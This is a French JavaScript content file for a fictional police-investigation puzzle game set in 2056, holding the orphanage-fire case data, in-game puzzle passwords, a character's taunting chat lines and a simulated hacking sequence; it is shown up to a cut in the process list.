/* =====================================================================
   GPD-OS — Contenu de l'enquête « Orphelinat »
   ---------------------------------------------------------------------
   Toute la matière narrative des nouvelles applications est ici :
   intranet, main courante, scellés, écoutes, réquisitions téléphoniques,
   vidéosurveillance, véhicules, mur d'enquête, intrusions de Fallen.

   ⚠ CONTENU PROVISOIRE : ces textes ont été rédigés pour faire tourner
   le jeu à partir des éléments déjà présents sur le site (rapport UECS
   de l'incendie de Saint-Joseph dans le terminal, fiche de Roberta…).
   Relisez-les et adaptez-les librement à l'histoire du roman.

   LA CLÉ DU DOSSIER ORPHELINAT (protocole PVDS, voir l'intranet) :
     NOM du responsable légal + 4 derniers chiffres du scellé principal
     + heure des faits constatée sur pièce (HHMM)
     = CALVINI + 0473 + 0149  →  CALVINI04730149
   ===================================================================== */
window.ENQ_DATA = {
  // Mot de passe du dossier (majuscules, espaces et tirets ignorés à la saisie)
  password: "CALVINI04730149",

  // Les trois éléments de la clé, révélés par les déductions du mur
  keyParts: [
    { id: "nom", label: "Responsable légal", value: "CALVINI", hint: "Nom de famille du responsable légal de l’établissement" },
    { id: "scelle", label: "Scellé principal", value: "0473", hint: "4 derniers chiffres du scellé principal de l’affaire" },
    { id: "heure", label: "Heure des faits", value: "0149", hint: "Heure constatée sur pièce, au format HHMM" },
  ],

  /* -------------------------------------------------------------------
     PIÈCES DU MUR D'ENQUÊTE
     Chaque pièce apparaît sur le mur quand le joueur la découvre.
     kind : personne · lieu · document · scelle · video · audio · telephone · vehicule · photo
     ------------------------------------------------------------------- */
  clues: {
    "l-orphelinat": { kind: "lieu", title: "Orphelinat Saint-Joseph", sub: "Secteur nord-ouest de Golza", src: "map", ico: "map" },
    "d-rapport-sj": { kind: "document", title: "Rapport UECS-2056-04-SJ", sub: "Incendie de l’orphelinat · 12/11/2056", src: "terminal", ico: "terminal" },
    "d-pvds": { kind: "document", title: "Note de service PVDS", sub: "Verrouillage des dossiers sensibles", src: "intranet", ico: "file-doc" },
    "p-roberta": { kind: "personne", title: "Roberta", sub: "Directrice de l’orphelinat", src: "database", img: "./assets/web/roberta.webp" },
    "d-mc-0240": { kind: "document", title: "Main courante · 02:40", sub: "12/11/2056 · appel à la gérante", src: "intranet", ico: "notes" },
    "s-registre": { kind: "scelle", title: "Scellés de l’affaire SJ", sub: "6 pièces placées sous scellé", src: "intranet", ico: "shield" },
    "a-labo": { kind: "audio", title: "Message vocal du labo", sub: "12/11/2056 · 06:31 · tonalités", src: "ecoutes", ico: "wave" },
    "t-anonyme": { kind: "telephone", title: "Ligne prépayée ··17 41", sub: "Auteur de l’alerte de 02:17", src: "telephonie", ico: "phone" },
    "v-feu": { kind: "video", title: "CAM-SJ-02 · 01:49", sub: "Premier signe du départ de feu", src: "cctv", ico: "cctv" },
    "v-vehicule": { kind: "video", title: "CAM-SJ-01 · 01:46", sub: "Fourgon clair · plaque GZ-4?7-?K", src: "cctv", ico: "cctv" },
    "veh-sj": { kind: "vehicule", title: "Fourgon GZ-417-AK", sub: "Véhicule de service de l’orphelinat", src: "database", ico: "car" },
    "p-fallen": { kind: "personne", title: "Fallen", sub: "Sujet 735 · en fuite", src: "database", img: "./assets/web/fallen.webp" },
  },

  /* -------------------------------------------------------------------
     DÉDUCTIONS : deux pièces reliées par le fil rouge
     part : élément de la clé révélé · unlock : déblocage dans une app
     ------------------------------------------------------------------- */
  links: [
    {
      a: "l-orphelinat",
      b: "p-roberta",
      title: "La responsable légale",
      text: "Roberta CALVINI, gérante de Saint-Joseph, en est la responsable légale. Elle a été jointe par téléphone à 02:40 : « hors de Golza » cette nuit-là.",
      part: "nom",
    },
    {
      a: "d-rapport-sj",
      b: "s-registre",
      title: "Six scellés, un seul qui compte",
      text: "Six pièces ont été saisies à Saint-Joseph. Le rapport ne dit pas laquelle a servi au départ de feu : c’est le labo qui désigne le scellé principal.",
    },
    {
      a: "a-labo",
      b: "s-registre",
      title: "Le scellé principal",
      text: "Le labo désigne le petit jerrican retrouvé dans la chapelle : scellé SJ-2056-0473. C’est lui qui a servi à allumer le feu.",
      part: "scelle",
    },
    {
      a: "t-anonyme",
      b: "l-orphelinat",
      title: "Quelqu’un était sur place",
      text: "La ligne qui a donné l’alerte bornait au relais Saint-Joseph dès 01:44, bien avant le feu. Réquisition des archives vidéo du parvis accordée.",
      unlock: "cctv-archives",
    },
    {
      a: "v-feu",
      b: "d-rapport-sj",
      title: "L’heure exacte",
      text: "La vidéo montre le premier signe du feu à 01:49, trois minutes avant l’estimation du rapport (01:52). Seule l’heure constatée sur pièce fait foi.",
      part: "heure",
    },
    {
      a: "v-vehicule",
      b: "veh-sj",
      title: "Le fourgon de l’orphelinat",
      text: "Le fourgon de service de Saint-Joseph s’arrête devant la grille à 01:46 et entre dans l’enceinte, trois minutes avant le feu. Qui le conduisait, alors que la gérante était « hors de Golza » ?",
    },
    {
      a: "d-pvds",
      b: "d-rapport-sj",
      title: "Un dossier verrouillé par l’affaire elle-même",
      text: "Le dossier Orphelinat relève du protocole PVDS : sa clé se cache dans les pièces de l’affaire UECS-2056-04-SJ.",
    },
    {
      a: "p-fallen",
      b: "l-orphelinat",
      title: "Le dernier refuge",
      text: "Selon la carte, l’orphelinat fut le dernier lieu de résidence connu de Fallen avant sa disparition.",
    },
  ],

  /* -------------------------------------------------------------------
     PISTES (objectifs du carnet) — indices progressifs, sans spoiler
     ------------------------------------------------------------------- */
  goals: [
    { id: "net", t: "Rétablir le réseau du poste", hints: ["Le Wi-Fi du commissariat est protégé par une clé.", "La DSI a jeté une note qu’elle aurait dû détruire."] },
    { id: "pvds", t: "Comprendre comment est verrouillé le dossier Orphelinat", hints: ["Les procédures internes sont publiées sur l’intranet.", "Intranet › Notes de service : cherchez le protocole des dossiers sensibles."] },
    { id: "nom", t: "Identifier le responsable légal de l’orphelinat", hints: ["Le fichier central connaît la directrice. La carte connaît le lieu.", "Épinglez la fiche et le lieu, puis reliez-les sur le mur d’enquête. La main courante de la nuit de l’incendie aide aussi."] },
    { id: "scelle", t: "Trouver le scellé principal de l’affaire", hints: ["Le terminal contient le numéro d’affaire de l’incendie.", "Le registre des scellés de l’intranet, puis le message vocal du labo dans Écoutes."] },
    { id: "heure", t: "Établir l’heure exacte des faits", hints: ["Qui a donné l’alerte ? La main courante a noté une réquisition téléphonique.", "Téléphonie, puis le mur d’enquête : ils débloquent les archives de la vidéosurveillance."] },
    { id: "open", t: "Ouvrir le dossier Orphelinat", hints: ["Assemblez la clé dans l’ordre du protocole PVDS.", "Le carnet affiche chaque élément trouvé. Pas d’espace, pas de tiret."] },
  ],

  /* -------------------------------------------------------------------
     INTRANET
     ------------------------------------------------------------------- */
  intranet: {
    news: [
      { d: "Aujourd’hui", t: "Mise à jour de sécurité GPD-OS 4.2.1", b: "Les postes redémarreront automatiquement ce soir à 23:00. Enregistrez vos travaux." },
      { d: "Hier", t: "Incident réseau – suites", b: "Suite à l’intrusion détectée sur le réseau de l’unité spéciale, les clés Wi-Fi ont été renouvelées. Les accès invités restent suspendus." },
      { d: "Cette semaine", t: "Rappel : verrouillez votre session", b: "Un poste laissé ouvert est un poste compromis. Les sessions se verrouillent seules après quelques minutes d’inactivité." },
    ],
    notes: [
      {
        id: "pvds",
        no: "NS-2056-114",
        t: "PVDS – Protocole de verrouillage des dossiers sensibles",
        from: "Direction centrale · Cellule archives",
        clue: "d-pvds",
        body: `<p>Afin qu’aucun agent n’ait à noter ou transmettre une clé, tout dossier numérique classé <strong>sensible</strong> est chiffré par une clé dérivée de l’affaire elle-même.</p>
<p>La clé se compose, <strong>dans cet ordre et sans séparateur</strong> :</p>
<ol>
<li>le <strong>NOM DE FAMILLE</strong> du responsable légal de l’établissement ou du lieu concerné ;</li>
<li>les <strong>QUATRE DERNIERS CHIFFRES</strong> du scellé principal de l’affaire, tel que désigné par le laboratoire ;</li>
<li>l’<strong>HEURE DES FAITS</strong> au format HHMM, <strong>telle que constatée sur pièce</strong> (enregistrement vidéo, horodatage). Les estimations figurant dans les rapports ne font pas foi.</li>
</ol>
<p class="in-ex">Exemple fictif : responsable DUPONT · scellé 2041-0087 · faits constatés à 23 h 05 → <code>DUPONT00872305</code></p>
<p>Toute tentative d’ouverture est journalisée.</p>`,
      },
      {
        id: "wifi",
        no: "NS-2056-109",
        t: "DSI – Renouvellement des clés Wi-Fi",
        from: "Direction des systèmes d’information",
        body: `<p>Note retirée de la diffusion à la demande de la DSI.</p><p class="in-muted">Les exemplaires papier doivent être détruits.</p>`,
      },
      {
        id: "num",
        no: "NS-2056-097",
        t: "Numérisation des pièces à conviction",
        from: "Laboratoire de police technique et scientifique",
        body: `<p>Les pièces photographiques sont désormais versées au format chiffré <code>.dat</code>. Elles ne sont lisibles qu’après traitement dans l’outil d’analyse forensique.</p><p>Une pièce validée est automatiquement versée à l’album de l’affaire.</p>`,
      },
      {
        id: "habil",
        no: "NS-2056-081",
        t: "Niveaux d’habilitation",
        from: "Direction centrale",
        body: `<p>Niveau 1 : agents · Niveau 2 : officiers · Niveau 3 : chefs d’unité · Niveau 4 : direction centrale et UECS.</p><p>Un chef d’unité ne peut consulter un dossier de niveau 4 qu’en reconstituant sa clé PVDS.</p>`,
      },
      { id: "n4a", no: "NS-2056-121", t: "Programme ██████ – coopération UECS", from: "Direction centrale", locked: true },
      { id: "n4b", no: "NS-2056-118", t: "Protocole « Phoenix »", from: "████████", locked: true },
    ],

    // Main courante : recherche par date (JJ/MM/AAAA)
    mainCourante: {
      "12/11/2056": [
        { h: "00:12", t: "Patrouille 12 – ronde secteur nord-ouest, RAS." },
        { h: "01:31", t: "Appel du voisinage, rue des Tanneurs : bruit de moteur prolongé. Pas de suite donnée." },
        { h: "01:58", t: "Patrouille 12 signale une lueur orangée en direction de Saint-Joseph. Se rend sur place." },
        {
          h: "02:17",
          t: "Appel d’un numéro masqué signalant un incendie à l’orphelinat Saint-Joseph. Appelant non identifié, raccroche après 48 s. Réquisition opérateur demandée : <strong>R-2056-1187</strong>.",
        },
        { h: "02:25", t: "Arrivée des équipes UECS (Capt. L. Vandenberg). Périmètre sécurisé, code secteur SJ-INC-2056." },
        {
          h: "02:40",
          clue: "d-mc-0240",
          t: "Mme Roberta <strong>CALVINI</strong>, gérante et responsable légale de l’établissement, jointe par téléphone. Déclare se trouver hors de Golza. Informée du sinistre.",
        },
        { h: "04:10", t: "Six scellés transmis au laboratoire PTS – affaire <strong>UECS-2056-04-SJ</strong>." },
        { h: "06:02", t: "Demande d’extraction des enregistrements vidéo du parvis : en attente de justification (réquisition)." },
      ],
      "11/11/2056": [
        { h: "18:40", t: "Main courante ouverte par le chef de poste." },
        { h: "21:15", t: "Plainte pour vol de carburant, station du Lac-Est. Bidons de 5 L dérobés. Réquisition opérateur : <strong>R-2056-1102</strong>." },
        { h: "23:02", t: "Patrouille 12 prend son service." },
      ],
      "02/09/2025": [
        { h: "05:42", t: "Signalement anonyme via hotline UECS : feu suspect, bord du lac, habitation isolée." },
        { h: "05:50", t: "Arrivée des équipes, périmètre sécurisé (GOLZA-LAK-05)." },
      ],
    },

    // Registre des scellés : recherche par numéro d'affaire
    scelles: {
      "UECS-2056-04-SJ": [
        { no: "SJ-2056-0412", o: "Fragments de câblage électrique", l: "Cuisine, rez-de-chaussée", s: "Analysé" },
        { no: "SJ-2056-0418", o: "Jerrican 20 L, vide", l: "Aile Est, réserve", s: "Analysé" },
        { no: "SJ-2056-0433", o: "Trousseau de clés (14 clés)", l: "Bureau de direction", s: "En attente" },
        { no: "SJ-2056-0451", o: "Registre des admissions, partiellement brûlé", l: "Bureau de direction", s: "Restauration" },
        { no: "SJ-2056-0473", o: "Jerrican 5 L, traces d’hydrocarbure léger", l: "Chapelle", s: "Analysé" },
        { no: "SJ-2056-0489", o: "Prélèvements ADN (10 dossiers)", l: "Étage principal", s: "En cours" },
      ],
      "UECS-2025-07-GOLZA": [
        { no: "GZ-2025-0071", o: "Projectiles 9 mm Luger (×2)", l: "Salon central", s: "Analysé" },
        { no: "GZ-2025-0072", o: "Résidus d’hydrocarbure léger", l: "Salon central", s: "Analysé" },
        { no: "GZ-2025-0075", o: "Double serrure intérieure", l: "Porte d’entrée", s: "Analysé" },
      ],
    },

    annuaire: [
      { n: "Aaron SÉLINA", r: "Chef d’unité · Unité spéciale", p: "4471-G", t: "Poste 4471" },
      { n: "Capt. L. VANDENBERG", r: "UECS · Feu & balistique", p: "—", t: "Poste 2310" },
      { n: "Lt. D. MOREAU", r: "UECS · Investigateur", p: "—", t: "Poste 2314" },
      { n: "Laboratoire PTS", r: "Police technique et scientifique", p: "Permanence", t: "Poste 3100" },
      { n: "Cellule téléphonie", r: "Réquisitions opérateurs", p: "Permanence", t: "Poste 3320" },
      { n: "Vidéoprotection", r: "Centre de supervision urbain", p: "24 h / 24", t: "Poste 3400" },
      { n: "DSI · Assistance", r: "Systèmes d’information", p: "8 h – 19 h", t: "Poste 2200" },
      { n: "Accueil du commissariat", r: "Standard", p: "24 h / 24", t: "17" },
    ],

    planning: [
      ["Lundi", "A. Sélina", "Patrouille 12", "Lt. Moreau"],
      ["Mardi", "A. Sélina", "Patrouille 7", "Capt. Vandenberg"],
      ["Mercredi", "Patrouille 3", "A. Sélina", "Lt. Moreau"],
      ["Jeudi", "A. Sélina", "Patrouille 12", "Capt. Vandenberg"],
      ["Vendredi", "Patrouille 7", "A. Sélina", "Lt. Moreau"],
      ["Samedi", "Astreinte", "Patrouille 12", "Astreinte"],
      ["Dimanche", "Astreinte", "Astreinte", "A. Sélina"],
    ],

    // Journal des connexions du compte d'Aaron (la ligne « now » est ajoutée en direct)
    connexions: [
      { d: "Il y a 2 j · 08:02", p: "GPD-4471 (ce poste)", ip: "10.12.4.71", s: "Session ouverte" },
      { d: "Il y a 2 j · 19:47", p: "GPD-4471 (ce poste)", ip: "10.12.4.71", s: "Session fermée" },
      { d: "Hier · 03:12", p: "POSTE-INCONNU", ip: "10.66.6.13", s: "Signature invalide · session ouverte", alert: true },
      { d: "Hier · 03:19", p: "POSTE-INCONNU", ip: "10.66.6.13", s: "Fichier déposé : <code>CONFIDENTIAL\\…</code>", alert: true },
      { d: "Hier · 03:20", p: "POSTE-INCONNU", ip: "10.66.6.13", s: "Session fermée · journal tronqué", alert: true },
      { d: "Hier · 08:11", p: "GPD-4471 (ce poste)", ip: "10.12.4.71", s: "Session ouverte" },
    ],
  },

  /* -------------------------------------------------------------------
     ÉCOUTES – messagerie vocale de la ligne d'Aaron
     dtmf : chiffres envoyés en tonalités à la fin du message
     ------------------------------------------------------------------- */
  voicemails: [
    {
      id: "labo",
      from: "Laboratoire PTS",
      num: "Poste 3100",
      d: "12/11/2056 · 06:31",
      dur: 24,
      clue: "a-labo",
      dtmf: "0473",
      lines: [
        [0, "Aaron, c’est le labo."],
        [2.5, "On a fini le tri des scellés de Saint-Joseph. Six pièces."],
        [6.5, "Le principal, c’est le petit jerrican. Celui de la chapelle. C’est lui qui a servi au départ."],
        [11.5, "La référence, je ne te la dis pas sur une ligne pas sûre… Je te la passe en tonalités, comme d’habitude."],
        [16, "[tonalités]"],
      ],
    },
    {
      id: "masque",
      from: "Numéro masqué",
      num: "—",
      d: "12/11/2056 · 02:31",
      dur: 9,
      lines: [
        [0, "[aucune parole]"],
        [2, "[respiration · crépitements en fond]"],
        [7.5, "[la communication est coupée]"],
      ],
    },
    {
      id: "accueil",
      from: "Accueil du commissariat",
      num: "17",
      d: "Hier · 08:20",
      dur: 8,
      lines: [
        [0, "Chef Sélina, c’est l’accueil. Votre nouveau badge est prêt."],
        [4, "Et la DSI demande que vous changiez votre mot de passe… encore."],
      ],
    },
  ],

  /* -------------------------------------------------------------------
     TÉLÉPHONIE – réquisitions opérateurs (fadettes + bornage)
     x / y : position du relais sur la carte de Golza (en %)
     ------------------------------------------------------------------- */
  requisitions: [
    {
      id: "R-2056-1187",
      line: "06 ·· ·· 17 41",
      type: "Ligne prépayée · titulaire non identifié",
      motif: "Appel signalant l’incendie de Saint-Joseph (main courante 02:17)",
      clue: "t-anonyme",
      relays: { NORD3: { n: "Golza Nord-3", x: 66, y: 16 }, SJ: { n: "Saint-Joseph", x: 31, y: 23 }, LAC: { n: "Lac-Est", x: 52, y: 58 } },
      rows: [
        { d: "11/11 · 23:10", e: "SMS reçu", c: "Numéro masqué", r: "NORD3", dur: "—" },
        { d: "12/11 · 01:31", e: "Connexion data", c: "—", r: "NORD3", dur: "2 min" },
        { d: "12/11 · 01:44", e: "Connexion data", c: "—", r: "SJ", dur: "1 min" },
        { d: "12/11 · 01:52", e: "Bornage passif", c: "—", r: "SJ", dur: "—" },
        { d: "12/11 · 02:17", e: "Appel sortant", c: "17 – Police secours", r: "LAC", dur: "0 min 48" },
        { d: "12/11 · 02:31", e: "Appel sortant", c: "Ligne de l’unité spéciale (A. Sélina)", r: "LAC", dur: "0 min 09" },
        { d: "12/11 · 02:33", e: "Ligne désactivée", c: "—", r: "—", dur: "—" },
      ],
    },
    {
      id: "R-2056-1102",
      line: "07 ·· ·· 03 88",
      type: "Abonnement · Station du Lac-Est",
      motif: "Plainte pour vol de carburant (main courante 11/11 · 21:15)",
      relays: { LAC: { n: "Lac-Est", x: 52, y: 58 } },
      rows: [
        { d: "11/11 · 21:09", e: "Appel sortant", c: "17 – Police secours", r: "LAC", dur: "3 min 12" },
        { d: "11/11 · 21:30", e: "Appel entrant", c: "Assureur", r: "LAC", dur: "6 min 40" },
      ],
    },
  ],

  /* -------------------------------------------------------------------
     VÉHICULES (onglet du fichier central) — « ? » = un caractère inconnu
     ------------------------------------------------------------------- */
  vehicles: [
    { plate: "GZ-417-AK", model: "Fourgon utilitaire, blanc", owner: "Association Orphelinat Saint-Joseph", note: "Véhicule de service. Gestionnaire : R. Calvini.", clue: "veh-sj" },
    { plate: "GZ-497-BK", model: "Berline, gris anthracite", owner: "Particulier", note: "Aucune observation." },
    { plate: "GZ-457-CK", model: "Scooter 125, noir", owner: "Particulier", note: "Déclaré volé le 03/11/2056." },
    { plate: "GZ-112-FL", model: "Break, bleu nuit", owner: "Préfecture de Golza", note: "Véhicule administratif." },
    { plate: "GZ-830-RM", model: "Camion-citerne", owner: "Station du Lac-Est", note: "Aucune observation." },
  ],

  /* -------------------------------------------------------------------
     VIDÉOSURVEILLANCE
     ------------------------------------------------------------------- */
  cctv: {
    live: [
      { id: "HALL", n: "CAM-01 · Hall du commissariat", img: "./assets/web/chimere-scroll3.webp" },
      { id: "PARK", n: "CAM-04 · Parking du personnel", img: "./assets/web/fallen-rue.webp" },
      { id: "NORD", n: "CAM-N3 · Quartier Nord", img: "./assets/web/chimere-scroll6.webp" },
      { id: "ENTR", n: "CAM-E2 · Ancien entrepôt", img: "./assets/web/bois.webp" },
    ],
    // Archives du parvis de Saint-Joseph : 01:30:00 → 02:30:00
    archiveDate: "12/11/2056",
    start: 1 * 3600 + 30 * 60,
    end: 2 * 3600 + 30 * 60,
    vanFrom: 1 * 3600 + 45 * 60 + 38, // le fourgon traverse le champ de CAM-SJ-01
    vanTo: 1 * 3600 + 46 * 60 + 22,
    fireAt: 1 * 3600 + 49 * 60 + 12, // premier signe du feu sur CAM-SJ-02
  },

  /* -------------------------------------------------------------------
     INTRUSIONS DE FALLEN (déclenchées par la progression, une seule fois)
     ------------------------------------------------------------------- */
  intrusions: {
    firstLink: { from: "■■■■■■", text: "Tu tires sur le bon fil, Aaron." },
    archive: { from: "■■■■■■", text: "Tu regardes enfin au bon endroit." },
    twoParts: {
      file: "lis_moi.txt",
      text: "Aaron,\n\nTu as presque fini de recoller les morceaux.\nOuvre-le. Et ne dis pas, après, que tu ne savais pas.\n\n— F.",
    },
    solved: { from: "■■■■■■", text: "Bienvenue dans le jeu." },
    camFlash: "JE TE VOIS",
  },
};

/* =====================================================================
   AJOUTS — démarrage par le chat, intranet, messagerie vocale, terminal,
   piratage (Sentinelle), relances de Fallen dans le chat chiffré.
   ⚠ CONTENU PROVISOIRE, à relire comme le reste de ce fichier.
   ===================================================================== */
Object.assign(window.ENQ_DATA.clues, {
  "x-intrus": { kind: "document", title: "Fichier de l’intrus", sub: "pour_aaron.txt · mis en quarantaine", src: "sentinelle", ico: "shield" },
});
window.ENQ_DATA.links.push({
  a: "x-intrus",
  b: "d-rapport-sj",
  title: "Les rapports arrondissent",
  text: "L’intrus le souligne lui-même : l’heure du rapport n’est qu’une estimation. Seule une image peut dater le départ du feu.",
});

Object.assign(window.ENQ_DATA, {
  // Pistes du carnet (remplacent la première liste)
  goals: [
    { id: "net", t: "Rétablir le réseau du poste", hints: ["Le Wi-Fi du commissariat est protégé par une clé.", "La DSI a jeté une note qu’elle aurait dû détruire."] },
    { id: "chat", t: "Lire en entier le message reçu sur la messagerie chiffrée", hints: ["Une conversation vous attend dans le Chat chiffré.", "Répondez jusqu’à ce que la connexion soit coupée."] },
    { id: "intranet", t: "Se connecter à l’intranet du commissariat", hints: ["L’identifiant, c’est le matricule. Le mot de passe, Aaron l’a noté quelque part sur ce poste.", "Terminal › dossier PERSONNEL : certains fichiers sont masqués. Essayez « ls -a »."] },
    { id: "pvds", t: "Comprendre comment est verrouillé le dossier Orphelinat", hints: ["Les procédures internes sont publiées sur l’intranet.", "Intranet › Notes de service : le protocole des dossiers sensibles."] },
    { id: "nom", t: "Identifier le responsable légal de l’orphelinat", hints: ["La main courante de la nuit de l’incendie nomme la gérante. Le fichier central exige son nom complet.", "Ouvrez la fiche de la gérante, épinglez l’orphelinat depuis la Carte, puis reliez-les sur le mur."] },
    { id: "scelle", t: "Trouver le scellé principal de l’affaire", hints: ["Le terminal (dossier ENQUETES) donne le numéro d’affaire ; l’intranet tient le registre des scellés.", "Le labo a laissé un message vocal. Le code de la messagerie ? Un mémo masqué d’Aaron en parle."] },
    { id: "hack", t: "Repousser l’intrusion sur le poste", hidden: true, hints: ["Ouvrez Sentinelle, le logiciel de sécurité du poste.", "Code administrateur : le matricule de l’agent. Arrêtez les processus d’éditeur inconnu, puis bloquez l’adresse de l’intrus."] },
    { id: "heure", t: "Établir l’heure exacte des faits", hints: ["Qui a donné l’alerte à 02:17 ? La main courante cite une réquisition : cherchez-la dans Téléphonie.", "Reliez la ligne et l’orphelinat sur le mur : les archives vidéo s’ouvriront. Capturez le tout premier signe du feu."] },
    { id: "open", t: "Ouvrir le dossier Orphelinat", hints: ["Assemblez la clé dans l’ordre du protocole PVDS.", "Le carnet affiche chaque élément trouvé. Pas d’espace, pas de tiret."] },
  ],

  // Connexion à l'intranet (le mot de passe est dans un mémo masqué du terminal)
  intranetLogin: { id: "4471G", pass: "azerty2056" },
  // Code de la messagerie vocale : l'heure de la connexion fantôme (journal intranet, 03:12)
  voicemailPin: "0312",

  /* Fichiers ajoutés au terminal (les noms commençant par « . » sont masqués : ls -a) */
  terminal: {
    PERSONNEL: {
      type: "dir",
      children: {
        "agent_4471G.info": {
          type: "file",
          content: `
> FICHIER agent_4471G.info<br>
> ------------------------<br>
> FICHE AGENT — POLICE DE GOLZA<br>
> Nom : SÉLINA Aaron<br>
> Matricule : 4471-G<br>
> Fonction : Chef de l’unité spéciale<br>
> Habilitation : niveau 3<br>
> Poste de travail : GPD-4471<br>
> Identifiant intranet : matricule (4471-G)<br>
> Mot de passe intranet : non stocké sur le poste (politique DSI, note NS-2056-109).
`,
        },
        ".memo_perso.txt": {
          type: "file",
          content: `
> FICHIER .memo_perso.txt<br>
> -----------------------<br>
Notes perso — À NE PAS LAISSER TRAÎNER (oui, je sais).<br><br>
- Intranet : <strong>azerty2056</strong>. La DSI exige « un mot de passe différent de celui de la session ». Techniquement, il l’est.<br>
- Messagerie vocale : le code, c’est l’heure exacte à laquelle ce fantôme s’est connecté à ma place (journal des connexions de l’intranet), au format HHMM. Comme ça, je ne l’oublierai pas.<br>
- Changer le mot de passe de la session. Un jour.
`,
        },
      },
    },
    ENQUETES: {
      type: "dir",
      children: {
        "index_affaires.txt": {
          type: "file",
          content: `
> FICHIER index_affaires.txt<br>
> --------------------------<br>
> AFFAIRES SUIVIES PAR L’UNITÉ SPÉCIALE<br><br>
UECS-2025-07-GOLZA · Double homicide et incendie, bord du lac · Classée (non élucidée)<br>
UECS-2056-04-SJ · Incendie de l’orphelinat Saint-Joseph · En cours — dossier numérique verrouillé (PVDS)<br>
GPD-2034-738 · Affaire Fallen · En cours<br>
GPD-2034-702 · Vols de carburant, station du Lac-Est · Classée
`,
        },
        SAINT_JOSEPH: {
          type: "dir",
          children: {
            "notes_aaron_SJ.txt": {
              type: "file",
              content: `
> FICHIER notes_aaron_SJ.txt<br>
> --------------------------<br>
Incendie de Saint-Joseph — ce qui ne colle pas :<br><br>
- Le rapport de Vandenberg estime le départ du feu à 01:52. ESTIMATION. Il me faut une image, pas une estimation.<br>
- Six scellés partis au labo. Lequel compte ? Le labo doit me laisser un message.<br>
- L’alerte de 02:17 vient d’un numéro masqué. La réquisition opérateur est notée dans la main courante.<br>
- La gérante était « hors de Golza ». Vérifier son identité complète au fichier central.<br>
- Le dossier « Orphelinat » est verrouillé selon le PVDS. Relire la note de service sur l’intranet.
`,
            },
          },
        },
      },
    },
  },
  // Dossier déposé par l'intrus, révélé par Sentinelle après le piratage
  quarantine: {
    ".quarantaine": {
      type: "dir",
      children: {
        "intrus_10-66-6-13.log": {
          type: "file",
          content: `
> FICHIER intrus_10-66-6-13.log<br>
> -----------------------------<br>
[03:12:04] Ouverture de session · signature invalide · hôte 10.66.6.13<br>
[03:19:41] Dépôt : CONFIDENTIAL\\…<br>
[03:20:02] Journal tronqué<br>
[aujourd’hui] Tentative d’exfiltration interrompue par Sentinelle
`,
        },
        "pour_aaron.txt": {
          type: "file",
          content: `
> FICHIER pour_aaron.txt<br>
> ----------------------<br>
Les rapports arrondissent, Aaron.<br>
Les caméras, jamais.<br><br>
— F.
`,
        },
      },
    },
  },

  // Fichier central : identité complète de Roberta + homonymes (fiches fictives)
  dbOverrides: { Roberta: { name: "Roberta Calvini", last: "Calvini" } },
  dbExtras: [
    { name: "Roberta Mancini", first: "Roberta", last: "Mancini", role: "Couturière", bio: ["Aucune observation."] },
    { name: "Roberta Duval", first: "Roberta", last: "Duval", role: "Retraitée de l’enseignement", bio: ["Aucune observation."] },
    { name: "Paolo Calvini", first: "Paolo", last: "Calvini", role: "Restaurateur", bio: ["Aucun lien de parenté établi avec R. Calvini."] },
    { name: "Aaron Morel", first: "Aaron", last: "Morel", role: "Chauffeur-livreur", bio: ["Contravention pour stationnement gênant (2055)."] },
    { name: "Lucie Varenne", first: "Lucie", last: "Varenne", role: "Étudiante", bio: ["Aucune observation."] },
    { name: "Nathan Lefèvre", first: "Nathan", last: "Lefèvre", role: "Mécanicien", bio: ["Aucune observation."] },
    { name: "John Calloway", first: "John", last: "Calloway", role: "Docker", bio: ["Rixe sur le port, classée sans suite."] },
  ],

  /* Relances de Fallen dans le chat chiffré (contact ANONYME)
     msgs : messages de Fallen · replies : échanges déclenchés par « Répondre » */
  fallenChat: {
    intranet: {
      msgs: ["azerty2056. Vraiment, Aaron ? Un chef d’unité devrait mieux choisir ses mots de passe.", "Regardez le journal des connexions. Je n’ai pas été très discret."],
      replies: [{ user: "C’était toi, à 03:12 ?", anon: "Qui d’autre se lèverait à cette heure-là pour vous ?" }],
    },
    carte: {
      msgs: ["Saint-Joseph. Vous êtes passé devant des centaines de fois sans jamais lever les yeux."],
      replies: [{ user: "Tu y as vécu.", anon: "J’y ai survécu. Nuance." }],
    },
    retour: {
      msgs: ["Vous revoilà. J’ai cru que vous aviez abandonné."],
      replies: [],
    },
    pvds: {
      msgs: ["Trois clés pour une seule porte. Vos collègues adorent les procédures, Aaron. Moi aussi : elles laissent des traces."],
      replies: [{ user: "Qu’y a-t-il dans ce dossier ?", anon: "Ce que Golza a préféré oublier. Ouvrez-le, et vous ne pourrez plus faire semblant." }],
    },
    nom: {
      msgs: ["Roberta. Toujours là quand il faut signer, jamais là quand il faut répondre."],
      replies: [{ user: "Elle n’était pas à Golza cette nuit-là.", anon: "C’est ce qu’elle a déclaré. Vous la croyez ?" }],
    },
    hack: { msgs: ["Voyons si votre poste est mieux gardé que vos secrets."], replies: [] },
    hackWon: {
      msgs: ["Pas mal, Aaron. Vous apprenez vite.", "Je vous ai laissé quelque chose en partant. Sentinelle l’a rangé dans un coin. Cherchez bien."],
      replies: [{ user: "Arrête de jouer avec moi.", anon: "Je ne joue pas. Je vous guide." }],
    },
    hackLost: { msgs: ["Trop lent. Recommencez. Et cette fois, regardez qui parle à votre place."], replies: [] },
    heure: {
      msgs: ["01:49. Trois minutes que le rapport a préféré arrondir.", "Trois minutes, c’est long, quand on brûle."],
      replies: [{ user: "Qui conduisait ce fourgon ?", anon: "Enfin une bonne question." }],
    },
    vault: { msgs: ["Le protocole est clair, Aaron. Le nom, le scellé, l’heure. Dans cet ordre."], replies: [] },
    end: {
      msgs: ["Vous l’avez ouvert. Maintenant, vous savez une partie de ce que je sais."],
      replies: [{ user: "Et maintenant ?", anon: "Maintenant, lisez. Tout est écrit." }],
    },
  },

  // Textes des prises de contrôle de l'écran
  takeovers: {
    start: "LE JEU COMMENCE, AARON.",
    ambient: ["JE VOUS REGARDE.", "VOUS N’ÊTES PAS SEUL SUR CE POSTE.", "VOUS CHERCHEZ AU MAUVAIS ENDROIT… OU PAS."],
    heure: "VOUS Y ÊTES PRESQUE.",
    end: "BIENVENUE DANS LE JEU.",
  },
  possess: ["> Bonsoir, Aaron.", "> 01:49.", "> Les machines ne mentent pas.", "> Elles se contentent d’obéir."],

  /* Piratage : à contrer avec Sentinelle */
  hack: {
    duration: 150, // secondes avant l'exfiltration complète
    adminCode: "4471G",
    remoteIp: "10.66.6.13",
    processes: [
      { n: "gpd-os.exe", pub: "Police de Golza · DSI", cpu: 3, net: "—" },
